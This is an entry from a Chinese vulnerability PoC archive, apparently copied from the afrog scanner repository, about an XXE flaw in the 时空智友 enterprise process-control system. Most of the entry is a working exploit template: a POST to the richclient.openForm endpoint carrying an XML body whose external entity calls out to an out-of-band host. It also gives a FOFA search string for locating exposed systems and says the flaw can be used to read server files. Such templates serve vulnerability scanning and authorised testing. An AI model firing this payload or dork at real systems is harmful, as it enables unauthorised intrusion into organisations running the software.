---
title: 'shikongzhiyou-richclient.openform-xxe: 时空智友企业流程化管控系统 XML 外部实体注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 时空智友
product: 时空智友企业流程化管控系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shikongzhiyou-richclient.openform-xxe.yaml
biupoc_url: https://poc.biu.life/ti/VaHYln1Z_-SS6hxaZLi10x1OHlwyubl1H5oX1QJjLgxcg0s1AmMDEuMzWyQQRSIQIwuungIPhwId-oi9dn19hied2q8fYAjpSvp6mseodrPXsbJywYUI111ipORTzs52zdpxQQunKxTdi9Jwuz2SbNLVApD_sTfZhhtuy3NOAFiV3z-gLw4
references:
- https://www.gm7.org/archives/29185
- https://security.zone.ci/secarticles/wx/485382.html
- https://ddpoc.com/DVB-2025-9746.html
- https://cn-sec.com/archives/4898059.html
- https://cve.imfht.com/intel/470998?lang=en
- https://github.com/advisories/GHSA-2gpj-j2rf-2376
- http://cn-sec.com/archives/tag/xml%E5%A4%96%E9%83%A8%E5%AE%9E%E4%BD%93%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E
- https://www.xtcaq.com/nd.jsp?id=9442
---

# shikongzhiyou-richclient.openform-xxe: 时空智友企业流程化管控系统 XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VaHYln1Z_-SS6hxaZLi10x1OHlwyubl1H5oX1QJjLgxcg0s1AmMDEuMzWyQQRSIQIwuungIPhwId-oi9dn19hied2q8fYAjpSvp6mseodrPXsbJywYUI111ipORTzs52zdpxQQunKxTdi9Jwuz2SbNLVApD_sTfZhhtuy3NOAFiV3z-gLw4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：时空智友企业流程化管控系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

时空智友企业流程化管控系统是一款企业信息管理软件，主要用于优化企业内部流程。然而，该系统可能存在 XML外部实体注入（XXE）漏洞，攻击者可以利用此漏洞读取服务器文件或执行恶意操作fofa: ody="login.jsp?login=null"

## PoC

```yaml
id: shikongzhiyou-richclient.openform-xxe

info:
  name: 时空智友企业流程化管控系统 XML 外部实体注入漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |
    时空智友企业流程化管控系统是一款企业信息管理软件，主要用于优化企业内部流程。然而，该系统可能存在 XML外部实体注入（XXE）漏洞，攻击者可以利用此漏洞读取服务器文件或执行恶意操作
    fofa: ody="login.jsp?login=null"
  reference:
    - https://blog.csdn.net/weixin_43981050/article/details/132984582
  tags: shikongzhiyou,xxe
  created: 2025/08/25

set:
  oob: oob()
  oobHTTP: oob.HTTP
  hostname: request.url.host

rules:
  r0:
    request:
      method: POST
      path: /formservice?service=richclient.openForm
      headers:
        Content-Type: application/xml
      body: |
        <?xml version="1.0"?>
        <!DOCTYPE foo [<!ENTITY xxe SYSTEM "{{oobHTTP}}">]>
        <request>
        <data>&xxe;</data>
        </request>
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolHTTP, 3)

expression: r0()
```

独立文件：[`pocs/2025/2025_shikongzhiyou-richclient-openform-xxe-时空智友企业流程化管控系统-xml-外部实体注入漏洞.yaml`](../../pocs/2025/2025_shikongzhiyou-richclient-openform-xxe-时空智友企业流程化管控系统-xml-外部实体注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shikongzhiyou-richclient.openform-xxe.yaml
- https://www.gm7.org/archives/29185
- https://security.zone.ci/secarticles/wx/485382.html
- https://ddpoc.com/DVB-2025-9746.html
- https://cn-sec.com/archives/4898059.html
- https://cve.imfht.com/intel/470998?lang=en
- https://github.com/advisories/GHSA-2gpj-j2rf-2376
- http://cn-sec.com/archives/tag/xml%E5%A4%96%E9%83%A8%E5%AE%9E%E4%BD%93%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E
- https://www.xtcaq.com/nd.jsp?id=9442
